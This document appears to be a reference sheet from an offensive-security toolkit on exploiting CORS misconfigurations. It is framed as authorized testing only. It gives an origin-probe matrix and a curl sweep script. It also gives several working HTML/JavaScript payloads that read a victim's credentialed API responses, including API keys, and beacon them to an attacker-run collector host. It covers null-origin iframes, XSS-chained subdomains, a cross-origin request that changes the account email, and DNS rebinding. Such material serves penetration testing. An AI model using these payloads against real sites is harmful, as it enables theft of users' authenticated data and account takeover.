# CORS Exploitation Arsenal — `godmode-cors`

Exhaustive origin-probe matrix and credentialed-read PoCs. **Authorized testing only** — exfiltrate only to a collector you control, pull one benign field from a test account you own. `SKILL.md` carries the curated subset; this is the long tail.

Legend: `api.target.example` = target API; `attacker-lab.test` / `collector.your-lab.test` = hosts you control; `<test>` = your own test session cookie.

---

## 1. Origin-probe matrix (which flaw each permutation reveals)

| `Origin:` sent | Reveals | Exploit origin you need |
|---|---|---|
| `https://evil.test` | arbitrary reflection | any domain you own |
| `null` | null trusted | sandboxed iframe / `data:` / `blob:` |
| `https://target.example.evil.test` | prefix `startsWith("https://target.example")` or `contains("target.example")` | subdomain of your domain |
| `https://evil.test/target.example` | `contains` on a full URL (only relevant when the server validates `Referer` or a URL parameter; browsers never put a path in `Origin`) | path on your domain |
| `https://eviltarget.example` | suffix `endsWith("target.example")` with no leading dot | register a look-alike ending in the target's domain |
| `https://sub.target.example` | any-subdomain trust | XSS/takeover on a real subdomain |
| `http://target.example` | protocol not pinned | downgrade (needs MITM/mixed-content) |
| `https://target.example:1337` | port stripped before compare | any port on target (limited) |
| `https://nottarget.example` | suffix check or regex without a leading anchor | register a look-alike ending in the target's domain |
| `https://targetxexample.evil.test` | unanchored regex with an unescaped dot | `https://targetxexample.yourdomain` |
| `https://targetbexample.com` | regex dot `.`→any-char | register the matching name |

```bash
# Automated sweep (watch only ACAO/ACAC; vary the Origin):
U=https://api.target.example/me ; C='Cookie: session=<test>'
for O in https://evil.test null https://target.example.evil.test https://eviltarget.example \
         https://sub.target.example http://target.example https://target.example:1337 \
         https://nottarget.example https://targetxexample.evil.test ; do
  printf '== %s\n' "$O"
  curl -sD - -o /dev/null "$U" -H "Origin: $O" -H "$C" | grep -iE 'access-control-allow-(origin|credentials)'
done
```

## 2. The invariant to prove exploitability

```text
Browser will NOT use  Access-Control-Allow-Origin: *  together with credentials.
=> To steal credentialed data the server must REFLECT A SPECIFIC origin (yours) AND send ACAC: true.
   ACAO:*            + no ACAC          -> read only PUBLIC/unauth responses (low impact)
   ACAO:<your origin>+ ACAC:true        -> HIGH: credentialed cross-origin read
   ACAO:*            + ACAC:true        -> INVALID, browser refuses (but see wildcard-reflection bug)
```

Wildcard-reflection bug (CVE-class): some middleware configured `allow_origins=['*'], allow_credentials=True` actually **reflects the request Origin** instead of emitting literal `*` — turning an "impossible" config into an exploitable credentialed read. Always send a concrete `Origin` and read what comes back.

## 3. Arbitrary reflected origin + credentials (primary PoC)

```html
<script>
fetch('https://api.target.example/me', {credentials:'include'})
  .then(r => r.text())
  .then(d => navigator.sendBeacon('https://collector.your-lab.test/x', d));
</script>
```

Chained multi-step (read a token, then use it on a second endpoint):

```html
<script>
fetch('https://api.target.example/me',{credentials:'include'}).then(r=>r.json()).then(me=>{
  return fetch('https://api.target.example/apikeys',{credentials:'include'});
}).then(r=>r.text()).then(d=>navigator.sendBeacon('https://collector.your-lab.test/x',d));
</script>
```

## 4. null-origin trust

```html
<!-- sandboxed iframe emits Origin: null -->
<iframe sandbox="allow-scripts" srcdoc="
  &lt;script&gt;
    fetch('https://api.target.example/me',{credentials:'include'})
      .then(r=>r.text()).then(d=>parent.postMessage(d,'*'));
  &lt;/script&gt;"></iframe>
<script>onmessage = e => navigator.sendBeacon('https://collector.your-lab.test/x', e.data);</script>
```

Other `null`-origin producers: `data:text/html,...` documents, `blob:` documents, some cross-origin redirects, and sandboxed frames without `allow-same-origin`.

## 5. Trusted-subdomain chaining

```text
1. Find XSS (stored/reflected/DOM) or a subdomain takeover on sub.target.example.
2. From that subdomain's JS context, fetch the sensitive API with credentials:'include'.
3. API reflects sub.target.example (trusted subdomain) + ACAC:true -> read succeeds.
4. Exfiltrate from the subdomain JS to your collector.
```

```html
<!-- Injected on sub.target.example via XSS: -->
<script>
fetch('https://api.target.example/me',{credentials:'include'})
  .then(r=>r.text()).then(d=>navigator.sendBeacon('https://collector.your-lab.test/x',d));
</script>
```

This upgrades a "mild" subdomain XSS into full authenticated-data theft on the main API.

## 6. Registrable-domain PoCs by comparator flaw

```text
startsWith("https://target.example") / contains -> host PoC on https://target.example.attacker-lab.test
startsWith("https://target")     -> host PoC on  https://target.attacker-lab.test
endsWith("target.com") (no dot)  -> register a look-alike such as attackertarget.com and host the PoC there
unescaped-dot regex /target.ex/  -> host PoC on  https://targetxexample.attacker-lab.test
endsWith(".target.com")          -> NOT satisfiable by registration (you can't own *.target.com) -> chain a real subdomain
```

## 7. Preflight considerations

```bash
# Non-simple requests trigger an OPTIONS preflight; the server must ALSO reflect your origin there.
curl -s -X OPTIONS https://api.target.example/me \
  -H 'Origin: https://evil.test' \
  -H 'Access-Control-Request-Method: GET' \
  -H 'Access-Control-Request-Headers: authorization' -D - -o /dev/null | grep -i access-control
# If the preflight does not allow your origin/method/headers, the real request is blocked
# regardless of the actual-response ACAO.
```

## 8. CORS-assisted CSRF (JSON APIs)

```javascript
// Permissive credentialed CORS lets attacker JS send an authenticated mutation a plain form can't
// (custom header + JSON) and read the result -> stronger than classic CSRF. Triage with godmode-csrf.
fetch('https://api.target.example/account',{method:'POST',credentials:'include',
  headers:{'Content-Type':'application/json'},body:'{"email":"attacker@evil.test"}'})
  .then(r=>r.text()).then(d=>navigator.sendBeacon('https://collector.your-lab.test/x',d));
```

## 9. Internal / localhost + DNS rebinding

```text
- A page on the victim's machine can read a localhost/internal service that emits wildcard or
  reflected CORS (assumed "localhost = trusted").
- DNS rebinding: serve a hostname that first resolves to your IP (to load JS), then re-resolves to
  127.0.0.1 / an internal IP; the page then fetches the internal service as same-origin, sidestepping
  CORS entirely. See godmode-ssrf and the GitHub Security "Localhost dangers" writeup.
- Private Network Access (PNA) preflights in modern browsers restrict public->private fetches;
  test whether the target enforces them.
```

## 10. Safe-PoC checklist

- Exfiltrate to **your** collector only; pull **one** benign field from **your** test account.
- Capture: request showing your `Origin`, response showing `ACAO: <your origin>` + `ACAC: true`, and the field arriving at your collector, with timestamps.
- For long-lived secrets (API keys/tokens) prove *readability* without transmitting/using the real value beyond the minimum.
